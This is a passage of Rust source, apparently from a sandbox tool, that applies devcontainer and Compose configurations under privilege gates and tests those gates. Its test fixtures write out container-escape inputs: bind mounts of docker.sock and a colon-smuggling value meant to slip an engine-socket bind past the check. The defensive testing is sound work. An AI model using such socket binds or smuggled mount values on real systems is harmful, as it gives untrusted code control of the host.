            MountOutcome::Unsupported(format!("devcontainer: tmpfs mount at '{target}' (skipped)"))
        }
    }
}

/// Classify a bind for the context-free review listing (`mounts_request`):
/// workspace folders substitute as empty, so a source built on them is judged
/// by its remaining text only.
fn mount_request_is_engine_socket(dc: &DevContainer, mount: &Mount) -> bool {
    if mount.kind != MountKind::Bind {
        return false;
    }
    let Some(source) = mount.source.as_deref() else {
        return false;
    };
    let ctx = SubstCtx {
        local_workspace_folder: String::new(),
        container_workspace_folder: String::new(),
        local_env: &|name: &str| std::env::var(name).ok(),
        container_env: &|_| None,
    };
    let mut report = SubstitutionReport::default();
    let source = ctx_subst(dc, source, &ctx, &|_| true, &mut report);
    engine_socket_request(&source).is_some()
}

/// The `EngineSocket` request for a substituted bind source that equals,
/// contains, or symlinks to an engine socket or thegn's state or runtime dir.
fn engine_socket_request(source: &str) -> Option<PrivilegeRequest> {
    let runtime = std::env::var_os("XDG_RUNTIME_DIR").map(PathBuf::from);
    let home = std::env::var_os("HOME").map(PathBuf::from);
    let mut protected =
        crate::sandbox_runtime_escape::engine_socket_paths(home.as_deref(), runtime.as_deref());
    protected.extend(crate::sandbox_runtime_escape::thegn_control_paths(
        &crate::util::xdg_state_home(),
        runtime.as_deref(),
    ));
    engine_socket_request_with_protected(source, &protected)
}

fn engine_socket_request_with_protected(
    source: &str,
    protected: &[PathBuf],
) -> Option<PrivilegeRequest> {
    let expanded = crate::util::expand_tilde(source);
    let source = crate::sandbox_runtime_escape::canonical_or_normalized(Path::new(&expanded));
    // A source inside a protected directory (e.g. a subdirectory of thegn's
    // runtime dir holding its control socket) reaches it as surely as the
    // directory itself.
    let inside_protected = protected.iter().any(|path| {
        source.starts_with(crate::sandbox_runtime_escape::canonical_or_normalized(path))
    });
    (inside_protected || crate::sandbox_runtime_escape::reaches_protected_path(&source, protected))
        .then_some(PrivilegeRequest::EngineSocket(source))
}

fn privilege_refusal(request: &PrivilegeRequest, origin: &RequestOrigin) -> String {
    match (request, origin) {
        (PrivilegeRequest::EngineSocket(path), RequestOrigin::RepoFile) => format!(
            "refused: engine-socket: devcontainer bind of '{}' reaches a container-engine \
             socket or thegn's control/state dir (needs a per-repo privilege grant)",
            path.display()
        ),
        _ => "refused: devcontainer privilege request".into(),
    }
}

/// Per-mount privilege flags (index-aligned with `dc.mounts`) plus one
/// refusal line per privileged mount, classified with the real context.
fn classify_privileged_mounts(
    dc: &DevContainer,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) -> (Vec<bool>, Vec<String>, RawCliMountEligibility) {
    let mut flags = Vec::with_capacity(dc.mounts.len());
    let mut refusals = Vec::new();
    let mut raw_cli_mount_eligibility = RawCliMountEligibility::default();
    for (index, mount) in dc.mounts.iter().enumerate() {
        let privileged = mount.kind == MountKind::Bind
            && match mount_to_sandbox(mount, index, ctx, local_env_allowed, report, dc) {
                MountOutcome::Privilege(request, origin) => {
                    refusals.push(privilege_refusal(&request, &origin));
                    raw_cli_mount_eligibility.issues.push(RawCliMountIssue {
                        index,
                        disposition: RawCliMountDisposition::Refused,
                    });
                    true
                }
                MountOutcome::Unsupported(_) => {
                    raw_cli_mount_eligibility.issues.push(RawCliMountIssue {
                        index,
                        disposition: RawCliMountDisposition::Skipped,
                    });
                    false
                }
                _ => false,
            };
        flags.push(privileged);
    }
    (flags, refusals, raw_cli_mount_eligibility)
}

/// Render a lifecycle [`Command`] to a single shell line with `${...}`
/// variables substituted. Argv form is shell-quoted so it runs literally.
fn command_to_shell(
    dc: &DevContainer,
    cmd: &Command,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) -> String {
    match cmd {
        Command::Shell(s) => ctx_subst(dc, s, ctx, local_env_allowed, report),
        Command::Argv(argv) => argv
            .iter()
            .map(|a| sh_quote(&ctx_subst(dc, a, ctx, local_env_allowed, report)))
            .collect::<Vec<_>>()
            .join(" "),
    }
}

fn ctx_subst(
    dc: &DevContainer,
    s: &str,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) -> String {
    let id = config_devcontainer_id(dc);
    let (value, seen) = match id {
        Some(id) => {
            devcontainer::substitute_with_devcontainer_id_report(s, ctx, &id, local_env_allowed)
        }
        None => devcontainer::substitute_with_report(s, ctx, local_env_allowed),
    };
    report.blocked_local_env.extend(seen.blocked_local_env);
    value
}

fn config_devcontainer_id(dc: &DevContainer) -> Option<String> {
    dc.config_path.as_ref().map(|path| {
        let repo = if path
            .parent()
            .and_then(Path::file_name)
            .is_some_and(|name| name == ".devcontainer")
        {
            path.parent().and_then(Path::parent).unwrap_or(path)
        } else if path
            .parent()
            .and_then(Path::parent)
            .and_then(Path::file_name)
            .is_some_and(|name| name == ".devcontainer")
        {
            path.parent()
                .and_then(Path::parent)
                .and_then(Path::parent)
                .unwrap_or(path)
        } else {
            path.parent().unwrap_or(path)
        };
        let rel = path.strip_prefix(repo).unwrap_or(path).to_path_buf();
        devcontainer::devcontainer_id(repo, &rel)
    })
}

/// Return the Dockerfile or Compose files selected by this devcontainer config.
/// Build context directory contents are not part of this referenced-file set.
pub fn referenced_files(
    dc: &crate::devcontainer::DevContainer,
    config_dir: &Path,
) -> Result<Vec<PathBuf>, String> {
    let references = match &dc.source {
        crate::devcontainer::ImageSource::Image(_) => Vec::new(),
        crate::devcontainer::ImageSource::Build(build) => vec![build.dockerfile.as_str()],
        crate::devcontainer::ImageSource::Compose(compose) => {
            compose.files.iter().map(String::as_str).collect()
        }
    };
    let mut paths = references
        .into_iter()
        .map(|reference| {
            resolve_under(config_dir, reference)
                .map(PathBuf::from)
                .map_err(|reason| format!("devcontainer reference `{reference}` {reason}"))
        })
        .collect::<Result<Vec<_>, _>>()?;
    paths.sort();
    paths.dedup();
    Ok(paths)
}

/// The kind of file reference found inside a Compose file.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum ComposeReferenceKind {
    EnvFile,
    Dockerfile,
    ExtendsFile,
    Include,
}

/// One file referenced from a Compose file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ComposeReference {
    pub kind: ComposeReferenceKind,
    pub path: PathBuf,
    pub required: bool,
}

/// Files one Compose file references, resolved against `base_dir` and
/// contained in the repository that `config_dir` belongs to.
///
/// Build context directories are checked for containment but are not returned;
/// their contents remain outside this closure.
pub fn compose_file_references(
    config_dir: &Path,
    base_dir: &Path,
    yaml: &str,
) -> Result<Vec<ComposeReference>, String> {
    // serde-saphyr resolves anchors, aliases and `<<:` merge keys while parsing
    // (with its default alias/size budgets on), so no separate merge pass.
    let document = serde_saphyr::from_str::<serde_json::Value>(yaml)
        .map_err(|_| "is not a valid Compose file".to_string())?;
    let root = document
        .as_object()
        .ok_or_else(|| "is not a valid Compose file".to_string())?;
    let mut references = Vec::new();
    if let Some(services) = mapping_value(root, "services")
        && let Some(services) = services.as_object()
    {
        for (_, service) in services {
            let Some(service) = service.as_object() else {
                continue;
            };
            if let Some(env_file) = mapping_value(service, "env_file") {
                collect_env_files(config_dir, base_dir, env_file, &mut references)?;
            }
            if let Some(build) = mapping_value(service, "build") {
                collect_build_files(config_dir, base_dir, build, &mut references)?;
            }
            if let Some(extends) = mapping_value(service, "extends")
                && let Some(extends) = extends.as_object()
                && let Some(file) = mapping_value(extends, "file")
            {
                let reference = file.as_str().ok_or_else(|| {
                    "Compose reference `extends.file` is not a string".to_string()
                })?;
                references.push(resolve_compose_reference(
                    config_dir,
                    base_dir,
                    reference,
                    ComposeReferenceKind::ExtendsFile,
                    true,
                )?);
            }
        }
    }
    if let Some(include) = mapping_value(root, "include") {
        collect_include(config_dir, base_dir, include, &mut references)?;
    }
    references.sort_by(|left, right| {
        left.path
            .cmp(&right.path)
            .then_with(|| left.kind.cmp(&right.kind))
            .then_with(|| left.required.cmp(&right.required))
    });
    references.dedup();
    Ok(references)
}

fn mapping_value<'a>(
    mapping: &'a serde_json::Map<String, serde_json::Value>,
    key: &str,
) -> Option<&'a serde_json::Value> {
    mapping.get(key)
}

fn collect_env_files(
    config_dir: &Path,
    base_dir: &Path,
    value: &serde_json::Value,
    references: &mut Vec<ComposeReference>,
) -> Result<(), String> {
    match value {
        serde_json::Value::String(path) => references.push(resolve_compose_reference(
            config_dir,
            base_dir,
            path,
            ComposeReferenceKind::EnvFile,
            true,
        )?),
        serde_json::Value::Array(paths) => {
            for item in paths {
                if let Some(path) = item.as_str() {
                    references.push(resolve_compose_reference(
                        config_dir,
                        base_dir,
                        path,
                        ComposeReferenceKind::EnvFile,
                        true,
                    )?);
                } else if let Some(item) = item.as_object() {
                    let path = mapping_value(item, "path")
                        .and_then(serde_json::Value::as_str)
                        .ok_or_else(|| {
                            "Compose reference `env_file.path` is not a string".to_string()
                        })?;
                    let required = mapping_value(item, "required")
                        .and_then(serde_json::Value::as_bool)
                        .unwrap_or(true);
                    references.push(resolve_compose_reference(
                        config_dir,
                        base_dir,
                        path,
                        ComposeReferenceKind::EnvFile,
                        required,
                    )?);
                } else {
                    return Err("Compose reference `env_file` has an invalid entry".to_string());
                }
            }
        }
        _ => return Err("Compose reference `env_file` has an invalid shape".to_string()),
    }
    Ok(())
}

fn collect_build_files(
    config_dir: &Path,
    base_dir: &Path,
    value: &serde_json::Value,
    references: &mut Vec<ComposeReference>,
) -> Result<(), String> {
    let (context, dockerfile, inline) = if let Some(context) = value.as_str() {
        (context, None, false)
    } else if let Some(build) = value.as_object() {
        let context = match mapping_value(build, "context") {
            Some(context) => context
                .as_str()
                .ok_or_else(|| "Compose reference `build.context` is not a string".to_string())?,
            None => ".",
        };
        let dockerfile = mapping_value(build, "dockerfile")
            .map(|dockerfile| {
                dockerfile.as_str().ok_or_else(|| {
                    "Compose reference `build.dockerfile` is not a string".to_string()
                })
            })
            .transpose()?;
        let inline = mapping_value(build, "dockerfile_inline").is_some();
        (context, dockerfile, inline)
    } else {
        return Err("Compose reference `build.context` has an invalid shape".to_string());
    };
    let resolved_context = resolve_compose_path(config_dir, base_dir, context)?;
    if let Some(dockerfile) = dockerfile {
        let path = resolve_compose_from_base(config_dir, &resolved_context, dockerfile)?;
        references.push(resolve_compose_reference_path(
            config_dir,
            dockerfile,
            path,
            ComposeReferenceKind::Dockerfile,
            true,
        )?);
    } else if !inline {
        references.push(resolve_compose_reference_path(
            config_dir,
            "Dockerfile",
            resolved_context.join("Dockerfile"),
            ComposeReferenceKind::Dockerfile,
            false,
        )?);
    }
    Ok(())
}

fn collect_include(
    config_dir: &Path,
    base_dir: &Path,
    value: &serde_json::Value,
    references: &mut Vec<ComposeReference>,
) -> Result<(), String> {
    match value {
        serde_json::Value::String(path) => references.push(resolve_compose_reference(
            config_dir,
            base_dir,
            path,
            ComposeReferenceKind::Include,
            true,
        )?),
        serde_json::Value::Array(items) => {
            for item in items {
                if let Some(path) = item.as_str() {
                    references.push(resolve_compose_reference(
                        config_dir,
                        base_dir,
                        path,
                        ComposeReferenceKind::Include,
                        true,
                    )?);
                } else if let Some(item) = item.as_object() {
                    let paths = mapping_value(item, "path")
                        .ok_or_else(|| "Compose reference `include.path` is missing".to_string())?;
                    let paths = if let Some(path) = paths.as_str() {
                        vec![path]
                    } else if let Some(paths) = paths.as_array() {
                        paths
                            .iter()
                            .map(|path| {
                                path.as_str().ok_or_else(|| {
                                    "Compose reference `include.path` is not a string".to_string()
                                })
                            })
                            .collect::<Result<Vec<_>, _>>()?
                    } else {
                        return Err("Compose reference `include.path` has an invalid shape".into());
                    };
                    for path in paths {
                        references.push(resolve_compose_reference(
                            config_dir,
                            base_dir,
                            path,
                            ComposeReferenceKind::Include,
                            true,
                        )?);
                    }
                    if let Some(env_file) = mapping_value(item, "env_file") {
                        collect_env_files(config_dir, base_dir, env_file, references)?;
                    }
                } else {
                    return Err("Compose reference `include` has an invalid entry".into());
                }
            }
        }
        _ => return Err("Compose reference `include` has an invalid shape".into()),
    }
    Ok(())
}

fn resolve_compose_reference(
    config_dir: &Path,
    base_dir: &Path,
    reference: &str,
    kind: ComposeReferenceKind,
    required: bool,
) -> Result<ComposeReference, String> {
    let path = resolve_compose_path(config_dir, base_dir, reference)?;
    Ok(ComposeReference {
        kind,
        path,
        required,
    })
}

fn resolve_compose_reference_path(
    config_dir: &Path,
    reference: &str,
    path: PathBuf,
    kind: ComposeReferenceKind,
    required: bool,
) -> Result<ComposeReference, String> {
    validate_compose_reference(reference)?;
    let checked = check_compose_containment(config_dir, &path, reference)?;
    Ok(ComposeReference {
        kind,
        path: checked,
        required,
    })
}

fn resolve_compose_path(
    config_dir: &Path,
    base_dir: &Path,
    reference: &str,
) -> Result<PathBuf, String> {
    let root = repository_root(config_dir);
    let canonical_root = root.canonicalize().map_err(|_| {
        format!("Compose reference `{reference}` cannot verify repository containment")
    })?;
    let canonical_dir = base_dir.canonicalize().map_err(|_| {
        format!("Compose reference `{reference}` cannot verify repository containment")
    })?;
    if !canonical_dir.starts_with(&canonical_root) {
        return Err(format!(
            "Compose reference `{reference}` escapes the repository through a symlink"
        ));
    }
    resolve_compose_from_base(config_dir, &canonical_dir, reference)
}

fn validate_compose_reference(reference: &str) -> Result<(), String> {
    let refuse = |reason: &str| format!("Compose reference `{reference}` {reason}");
    if reference.contains('$') {
        return Err(refuse(
            "uses variable interpolation; thegn cannot verify it",
        ));
    }
    if reference.contains("://") || reference.starts_with("git@") {
        return Err(refuse("is a remote build context"));
    }
    if Path::new(reference).is_absolute() {
        return Err(refuse("is absolute"));
    }
    Ok(())
}

fn resolve_compose_from_base(
    config_dir: &Path,
    base: &Path,
    reference: &str,
) -> Result<PathBuf, String> {
    validate_compose_reference(reference)?;
    let refuse = |reason: &str| format!("Compose reference `{reference}` {reason}");
    let root = repository_root(config_dir).canonicalize().map_err(|_| {
        format!("Compose reference `{reference}` cannot verify repository containment")
    })?;
    let relative_dir = base
        .strip_prefix(&root)
        .map_err(|_| refuse("escapes the repository"))?;
    let reference_path = Path::new(reference);
    let mut parts: Vec<std::ffi::OsString> = relative_dir
        .components()
        .filter_map(|component| match component {
            std::path::Component::Normal(part) => Some(part.to_os_string()),
            _ => None,
        })
        .collect();
    for component in reference_path.components() {
        match component {
            std::path::Component::Normal(part) => parts.push(part.to_os_string()),
            std::path::Component::CurDir => {}
            std::path::Component::ParentDir => {
                return Err(refuse(
                    "uses parent traversal (escapes the repository policy)",
                ));
            }
            std::path::Component::RootDir | std::path::Component::Prefix(_) => {
                return Err(refuse("escapes the repository"));
            }
        }
    }
    let resolved = parts.into_iter().fold(root, |path, part| path.join(part));
    check_compose_containment(config_dir, &resolved, reference)
}

fn check_compose_containment(
    config_dir: &Path,
    resolved: &Path,
    reference: &str,
) -> Result<PathBuf, String> {
    let root = repository_root(config_dir);
    let canonical_root = root.canonicalize().map_err(|_| {
        format!("Compose reference `{reference}` cannot verify repository containment")
    })?;
    let relative = match resolved.strip_prefix(&canonical_root) {
        Ok(relative) => relative,
        Err(_) => {
            let mut existing = resolved;
            while std::fs::symlink_metadata(existing).is_err() {
                let Some(parent) = existing.parent() else {
                    return Err(format!(
                        "Compose reference `{reference}` cannot verify repository containment"
                    ));
                };
                existing = parent;
            }
            if existing
                .canonicalize()
                .is_ok_and(|canonical| !canonical.starts_with(&canonical_root))
            {
                return Err(format!(
                    "Compose reference `{reference}` escapes the repository through a symlink"
                ));
            }
            return Err(format!(
                "Compose reference `{reference}` escapes the repository"
            ));
        }
    };
    let mut current = canonical_root.clone();
    for component in relative.components() {
        if let std::path::Component::Normal(part) = component {
            current.push(part);
            match std::fs::symlink_metadata(&current) {
                Ok(metadata) if metadata.file_type().is_symlink() => {
                    // A symlink is fine while its canonical target stays inside
                    // the canonical repository root.
                    match current.canonicalize() {
                        Ok(target) if target.starts_with(&canonical_root) => {}
                        Ok(_) => {
                            return Err(format!(
                                "Compose reference `{reference}` escapes the repository through a symlink"
                            ));
                        }
                        Err(_) => {
                            return Err(format!(
                                "Compose reference `{reference}` cannot verify repository containment"
                            ));
                        }
                    }
                }
                Ok(_) => {}
                Err(error) if error.kind() == std::io::ErrorKind::NotFound => break,
                Err(_) => {
                    return Err(format!(
                        "Compose reference `{reference}` cannot verify repository containment"
                    ));
                }
            }
        }
    }
    if !current.starts_with(&canonical_root) {
        return Err(format!(
            "Compose reference `{reference}` escapes the repository through a symlink"
        ));
    }
    Ok(resolved.to_path_buf())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::devcontainer::parse;

    fn ctx() -> SubstCtx<'static> {
        SubstCtx {
            local_workspace_folder: "/home/u/proj".into(),
            container_workspace_folder: "/workspaces/proj".into(),
            local_env: &|_| None,
            container_env: &|_| None,
        }
    }

    #[test]
    fn default_workspace_folder() {
        assert_eq!(
            default_container_workspace_folder("/home/u/my-repo"),
            "/workspaces/my-repo",
            "default workspace folder uses the sanitized repository basename"
        );
        assert_eq!(
            default_container_workspace_folder("/home/u/my-repo/"),
            "/workspaces/my-repo",
            "default workspace folder trims a trailing separator before choosing the basename"
        );
    }

    #[test]
    fn image_fills_only_when_unpinned() {
        let dc = parse(r#"{ "image": "node:20" }"#).unwrap();
        let mut sb = SandboxConfig::default();
        apply_to_sandbox(&dc, &mut sb, &ctx());
        assert_eq!(
            sb.image, "node:20",
            "an unpinned image adopts the devcontainer fixture image"
        );

        // A user-pinned image wins.
        let mut sb2 = SandboxConfig {
            image: "debian:stable".into(),
            ..Default::default()
        };
        apply_to_sandbox(&dc, &mut sb2, &ctx());
        assert_eq!(
            sb2.image, "debian:stable",
            "an explicitly pinned image remains unchanged"
        );
    }

    #[test]
    fn mounts_ports_env_fold_in() {
        let dc = parse(
            r#"{
                "image": "x",
                "mounts": [
                    { "source": "/host/cache", "target": "/cache", "type": "bind" },
                    { "source": "named-vol", "target": "/data", "type": "volume" },
                    { "source": "/ro", "target": "/ro", "type": "bind", "readonly": true }
                ],
                "forwardPorts": [3000, "5432:5432"],
                "containerEnv": { "TZ": "UTC" },
                "remoteEnv": { "API": "${localWorkspaceFolder}/x" }
            }"#,
        )
        .unwrap();
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(warns.is_empty(), "unexpected warnings: {warns:?}");
        assert!(sb.mounts.contains(&"/host/cache:/cache".to_string()));
        assert!(sb.mounts.contains(&"/ro:/ro:ro".to_string()));
        assert_eq!(
            sb.volumes.get("named-vol").map(String::as_str),
            Some("/data")
        );
        assert!(sb.ports.contains(&"3000:3000".to_string()));
        assert!(sb.ports.contains(&"5432:5432".to_string()));
        // env + variable substitution landed in init_script exports.
        assert!(sb.init_script.contains("export TZ=UTC"));
        assert!(sb.init_script.contains("export API=/home/u/proj/x"));
    }

    #[test]
    fn docker_sock_mount_is_privilege_request() {
        let dc = parse(
            r#"{"mounts":[{"source":"/var/run/docker.sock","target":"/run/docker.sock","type":"bind"}]}"#,
        )
        .unwrap();
        assert!(mounts_request(&dc).is_none());
        assert!(matches!(
            engine_socket_request("/var/run/docker.sock"),
            Some(PrivilegeRequest::EngineSocket(_))
        ));
    }

    fn source_reaches_engine_socket(source: &Path, protected: &[PathBuf]) -> bool {
        engine_socket_request_with_protected(&source.to_string_lossy(), protected).is_some()
    }

    #[test]
    fn run_user_dir_mount_detected() {
        let protected = vec![PathBuf::from("/run/user/1234/podman/podman.sock")];
        assert!(source_reaches_engine_socket(
            Path::new("/run/user/1234"),
            &protected
        ));
        assert!(source_reaches_engine_socket(Path::new("/run"), &protected));
    }

    #[cfg(unix)]
    #[test]
    fn symlink_to_socket_detected() {
        let dir = tempfile::tempdir().unwrap();
        let link = dir.path().join("engine.sock");
        std::os::unix::fs::symlink("/run/docker.sock", &link).unwrap();
        assert!(source_reaches_engine_socket(
            &link,
            &[PathBuf::from("/run/docker.sock")]
        ));
    }

    #[test]
    fn control_dir_mount_detected() {
        let state = PathBuf::from("/tmp/test-state/thegn");
        let runtime = PathBuf::from("/run/user/1234/thegn");
        let protected = vec![state.clone(), runtime.clone()];
        assert!(source_reaches_engine_socket(
            Path::new("/tmp/test-state"),
            &protected
        ));
        assert!(source_reaches_engine_socket(&runtime, &protected));
    }

    #[test]
    fn mount_inside_control_dir_detected() {
        let runtime = PathBuf::from("/run/user/1234/thegn");
        let protected = vec![runtime.clone()];
        assert!(source_reaches_engine_socket(
            &runtime.join("sockets"),
            &protected
        ));
        assert!(!source_reaches_engine_socket(
            Path::new("/run/user/1234/thegn-other"),
            &protected
        ));
    }

    #[test]
    fn colon_in_bind_cannot_smuggle_engine_socket() {
        // `/run/docker.sock:/sock` + target `ro` would lower to the spec
        // `/run/docker.sock:/sock:ro`, which the mount parser reads as a bind
        // of the engine socket — past the check on the unsplit source.
        let dc = parse(
            r#"{"mounts":[
                {"source":"/run/docker.sock:/sock","target":"ro","type":"bind"},
                {"source":"/workspace/cache","target":"/cache:ro","type":"bind"}
            ]}"#,
        )
        .unwrap();
        let mut sb = SandboxConfig::default();
        let before = sb.mounts.clone();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert_eq!(sb.mounts, before);
        assert_eq!(
            warns.iter().filter(|w| w.contains("contains ':'")).count(),
            2,
            "{warns:?}"
        );
        assert!(warns.iter().all(|warning| !warning.contains("/run/docker.sock")));
        assert!(warns.iter().any(|warning| warning.contains("#1 source")));
        assert!(warns.iter().any(|warning| warning.contains("#2 target")));
    }

    #[test]
    fn colon_warning_does_not_log_substituted_source() {
        let dc = parse(
            r#"{"mounts":[{"source":"${localEnv:SECRET_PATH}","target":"/cache","type":"bind"}]}"#,
        )
        .unwrap();
        let local_env = |name: &str| (name == "SECRET_PATH").then(|| "/private:secret".into());
        let ctx = SubstCtx {
            local_workspace_folder: "/worktree".into(),
            container_workspace_folder: "/worktree".into(),
            local_env: &local_env,
            container_env: &|_| None,
        };
        let warnings = apply_to_sandbox(&dc, &mut SandboxConfig::default(), &ctx);
        assert!(warnings.iter().any(|warning| warning.contains("source contains ':'")));
        assert!(warnings.iter().all(|warning| !warning.contains("/private:secret")));
    }

    #[test]
    fn tilde_source_uses_native_mount_home_expansion_for_protected_check() {
        let home = crate::util::home();
        let protected = [home.join("thegn-protected-test")];
        assert!(engine_socket_request_with_protected(
            "~/thegn-protected-test/child",
            &protected
        )
        .is_some());
    }

    #[test]
    fn approved_mounts_request_still_refuses_engine_socket() {
        let dc = parse(
            r#"{"mounts":[{"source":"/run/docker.sock","target":"/run/docker.sock","type":"bind"},{"source":"/workspace/cache","target":"/cache","type":"bind"}]}"#,
        )
        .unwrap();
        let approvals = approvals_for(&dc);
        let mut sb = SandboxConfig::default();
        let outcome = apply_gated(&dc, &mut sb, &ctx(), "/w", &approvals);
        assert!(!sb.mounts.iter().any(|mount| mount.contains("docker.sock")));
        assert!(
            sb.mounts
                .iter()
                .any(|mount| mount == "/workspace/cache:/cache")
        );
        assert!(
            outcome
                .warnings
                .iter()
                .any(|warning| { warning.starts_with("refused: engine-socket") })
        );
        assert!(!outcome.raw_cli_mount_eligibility.is_eligible());
        assert_eq!(
            outcome.raw_cli_mount_eligibility.issues,
            vec![RawCliMountIssue {
                index: 0,
                disposition: RawCliMountDisposition::Refused,
            }]
        );
    }

    #[test]
    fn devcontainer_volume_records_its_owner_id() {
        let mut dc =
            parse(r#"{"mounts":[{"source":"named-vol","target":"/data","type":"volume"}]}"#)
                .unwrap();
        dc.config_path = Some(std::path::PathBuf::from(
            "/repo/.devcontainer/devcontainer.json",
        ));
        let owner = devcontainer::devcontainer_id(
            Path::new("/repo"),
            Path::new(".devcontainer/devcontainer.json"),
        );
        let mut sb = SandboxConfig::default();
        fold_mounts(
            &dc,
            &mut sb,
            &ctx(),
            &|_| false,
            &mut SubstitutionReport::default(),
        );
        assert_eq!(
            sb.volume_owners.get("named-vol"),
            Some(&owner),
            "a fixture volume with a config path records that config as owner"
        );

        let no_path =
            parse(r#"{"mounts":[{"source":"named-vol","target":"/data","type":"volume"}]}"#)
                .unwrap();
        let mut unbound = SandboxConfig::default();
        fold_mounts(
            &no_path,
            &mut unbound,
            &ctx(),
            &|_| false,
            &mut SubstitutionReport::default(),
        );
        assert!(
            !unbound.volume_owners.contains_key("named-vol"),
            "the named-vol fixture without a config path has no inferred owner"
        );
    }

    #[test]
    fn user_configured_volume_is_not_owner_bound() {
        let mut dc =
            parse(r#"{"mounts":[{"source":"named-vol","target":"/data","type":"volume"}]}"#)
                .unwrap();
        dc.config_path = Some(std::path::PathBuf::from(
            "/repo/.devcontainer/devcontainer.json",
        ));
        let mut sb = SandboxConfig {
            volumes: [("named-vol".into(), "/user-data".into())]
                .into_iter()
                .collect(),
            ..SandboxConfig::default()
        };
        fold_mounts(
            &dc,
            &mut sb,
            &ctx(),
            &|_| false,
            &mut SubstitutionReport::default(),
        );
        assert_eq!(
            sb.volumes.get("named-vol").map(String::as_str),
            Some("/user-data")
        );
        assert!(!sb.volume_owners.contains_key("named-vol"));
    }

    #[test]
    fn tmpfs_and_anonymous_mounts_warn() {
        let dc = parse(
            r#"{ "image": "x", "mounts": [
                { "target": "/t", "type": "tmpfs" },
                { "target": "/a", "type": "volume" }
            ] }"#,
        )
        .unwrap();
        let mut sb = SandboxConfig::default();
        let before = sb.mounts.len();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert_eq!(
            warns.len(),
            2,
            "tmpfs and anonymous volume fixtures each warn"
        );
        // Neither unsupported mount was added.
        assert_eq!(
            sb.mounts.len(),
            before,
            "unsupported tmpfs and anonymous volume fixtures are not added"
        );
    }

    #[test]
    fn container_env_exports_precede_poststart_commands() {
        let dc = parse(
            r#"{ "image": "x",
                "containerEnv": { "TZ": "UTC" },
                "postStartCommand": "echo tz" }"#,
        )
        .unwrap();
        let mut sb = SandboxConfig::default();
        apply_to_sandbox(&dc, &mut sb, &ctx());
        let env = sb.init_script.find("export TZ=UTC").expect("env export");
        let start = sb.init_script.find("echo tz").expect("postStart command");
        assert!(
            env < start,
            "env export must run before postStart: {}",
            sb.init_script
        );

        let mut gated = SandboxConfig::default();
        apply_gated(&dc, &mut gated, &ctx(), "/w", &approvals_for(&dc));
        let env = gated
            .init_script
            .find("export TZ=UTC")
            .expect("gated env export");
        let start = gated
            .init_script
            .find("echo tz")
            .expect("gated postStart command");
        assert!(
            env < start,
            "gated env export must run before postStart: {}",
            gated.init_script
        );
    }

    #[test]
    fn poststart_and_postattach_go_to_init_script() {
        let dc = parse(
            r#"{ "image": "x",
                "postStartCommand": "start-svc",
                "postAttachCommand": ["echo", "hi there"] }"#,
        )
        .unwrap();
        let mut sb = SandboxConfig::default();
        apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.init_script.contains("start-svc"));
        // argv form is shell-quoted.
        assert!(sb.init_script.contains("echo 'hi there'"));
    }

    #[test]
    fn init_script_appends_to_existing() {
        let dc = parse(r#"{ "image": "x", "postStartCommand": "svc" }"#).unwrap();
        let mut sb = SandboxConfig {
            init_script: "existing".into(),
            ..Default::default()
        };
        apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.init_script.starts_with("existing"));
        assert!(sb.init_script.contains("svc"));
    }

    #[test]
    fn initialize_goes_to_prepare() {
        let dc = parse(r#"{ "image": "x", "initializeCommand": "host-setup.sh" }"#).unwrap();
        let mut sb = SandboxConfig::default();
        apply_to_sandbox(&dc, &mut sb, &ctx());
        assert_eq!(
            sb.prepare,
            vec!["host-setup.sh".to_string()],
            "initializeCommand from the sanitized fixture is scheduled in prepare"
        );
    }

    #[test]
    fn lifecycle_one_time_steps_ordered() {
        let dc = parse(
            r#"{ "image": "x",
                "onCreateCommand": "a",
                "updateContentCommand": ["b", "c"],
                "postCreateCommand": "d" }"#,
        )
        .unwrap();
        let steps = lifecycle_steps(&dc, "/w", &ctx());
        let ids: Vec<_> = steps.iter().map(|s| s.id.as_str()).collect();
        assert_eq!(
            ids,
            vec![
                "devcontainer.onCreate.0",
                "devcontainer.updateContent.0",
                "devcontainer.postCreate.0"
            ]
        );
        // Each cd's into the workdir.
        assert!(matches!(&steps[0].kind, StepKind::Exec(s) if s == "cd /w && a"));
        assert!(matches!(&steps[1].kind, StepKind::Exec(s) if s == "cd /w && b c"));
    }

    fn approvals_for(dc: &DevContainer) -> Approvals {
        Approvals::from_canonical(gate_requests(dc).iter().map(|r| r.canonical()))
    }

    #[test]
    fn gated_apply_denies_until_approved() {
        let dc = parse(
            r#"{ "image": "node:20", "forwardPorts": [3000],
                "postCreateCommand": "npm ci" }"#,
        )
        .unwrap();
        // Nothing approved → nothing applies, everything pends.
        let mut sb = SandboxConfig::default();
        let o = apply_gated(&dc, &mut sb, &ctx(), "/w", &Approvals::deny_all());
        assert!(sb.image.is_empty());
        assert!(o.steps.is_empty());
        let keys: Vec<_> = o.pending.iter().map(|r| r.key.as_str()).collect();
        assert!(keys.contains(&"devcontainer.image"));
        assert!(keys.contains(&"devcontainer.ports"));
        assert!(keys.contains(&"devcontainer.lifecycle"));

        // Approve all → everything applies, nothing pends.
        let mut sb2 = SandboxConfig::default();
        let o2 = apply_gated(&dc, &mut sb2, &ctx(), "/w", &approvals_for(&dc));
        assert!(o2.pending.is_empty());
        assert_eq!(
            sb2.image, "node:20",
            "approval applies the fixture image when the destination is unpinned"
        );
        assert!(sb2.ports.contains(&"3000:3000".to_string()));
        assert_eq!(o2.steps.len(), 1);
        assert_eq!(o2.steps[0].id, "devcontainer.postCreate.0");
    }

    #[test]
    fn gated_env_applies_ungated() {
        let dc = parse(r#"{ "image": "x", "containerEnv": { "TZ": "UTC" } }"#).unwrap();
        let mut sb = SandboxConfig::default();
        // Deny everything — env still lands (literal values, no host widening).
